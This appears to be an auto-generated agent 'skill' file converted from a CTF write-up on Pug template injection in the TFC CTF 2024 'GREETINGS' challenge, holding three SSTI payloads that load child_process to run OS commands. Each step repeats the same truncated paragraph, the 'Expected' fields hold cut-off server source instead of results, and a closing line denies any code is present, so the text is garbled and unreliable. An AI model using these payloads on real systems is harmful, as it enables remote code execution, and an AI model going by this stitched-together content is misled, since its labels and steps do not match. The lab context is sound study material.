---
id: challenge-greetings-236642
name: GREETINGS
description: Solved by: @siunam 234 solves / 50 points Author: @skyv3il Difficulty: Warmup Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [greetings, command_injection, tfc ctf 2024]
tools: [burpsuite, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-fb3c90231fa4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# GREETINGS

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-fb3c90231fa4.json` (`TECH-2B62D9E5E61BCF4D`)
**Source validation:** `imported`

## When to use

- GREETINGS
- command_injection
- TFC CTF 2024

## Steps

### 1. Exploitation

Armed with the above information, we can confirm that this web application is vulnerable to PugJs SSTI! In HackTricks's PugJs SSTI payload, we can achieve Remote Code Execution (RCE) via the following payload: I won't go into the details of this payload, but it basically loads the child_process Node.js module and uses function exec to execute OS commands. However, if we send the request with the above payload, it won't display the executed OS command result: This is because the above payload is Documented artifact: #{function(){localLoad=global.process.mainModule.constructor._load;sh=localLoad("child_process").exec('touch /tmp/pwned.txt')}()}

**Expected:** const express = require('express'); const pug = require('pug'); const app = express(); const port = 8000; app.set('view engine', 'pug'); app.set('views', './views'); app.get('/', (req, res) => { res.render('index'); }); app.get('/result', (req, res) => { // Get the username from the query string const username = req.query.username || 'Guest'; // Vulnerable Implementation const templateString = ` doctype html html(lang="en") head meta(charset="UTF-8") meta(name="viewport" content="width=device-wi

### 2. Exploitation (command 2)

Armed with the above information, we can confirm that this web application is vulnerable to PugJs SSTI! In HackTricks's PugJs SSTI payload, we can achieve Remote Code Execution (RCE) via the following payload: I won't go into the details of this payload, but it basically loads the child_process Node.js module and uses function exec to execute OS commands. However, if we send the request with the above payload, it won't display the executed OS command result: This is because the above payload is Documented artifact: #{global.process.mainModule.constructor._load("child_process").exec('id')}

**Expected:** const express = require('express'); const pug = require('pug'); const app = express(); const port = 8000; app.set('view engine', 'pug'); app.set('views', './views'); app.get('/', (req, res) => { res.render('index'); }); app.get('/result', (req, res) => { // Get the username from the query string const username = req.query.username || 'Guest'; // Vulnerable Implementation const templateString = ` doctype html html(lang="en") head meta(charset="UTF-8") meta(name="viewport" content="width=device-wi

### 3. Exploitation (command 3)

Armed with the above information, we can confirm that this web application is vulnerable to PugJs SSTI! In HackTricks's PugJs SSTI payload, we can achieve Remote Code Execution (RCE) via the following payload: I won't go into the details of this payload, but it basically loads the child_process Node.js module and uses function exec to execute OS commands. However, if we send the request with the above payload, it won't display the executed OS command result: This is because the above payload is Documented artifact: #{global.process.mainModule.constructor._load("child_process").execSync('id')}

**Expected:** const express = require('express'); const pug = require('pug'); const app = express(); const port = 8000; app.set('view engine', 'pug'); app.set('views', './views'); app.get('/', (req, res) => { res.render('index'); }); app.get('/result', (req, res) => { // Get the username from the query string const username = req.query.username || 'Guest'; // Vulnerable Implementation const templateString = ` doctype html html(lang="en") head meta(charset="UTF-8") meta(name="viewport" content="width=device-wi

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
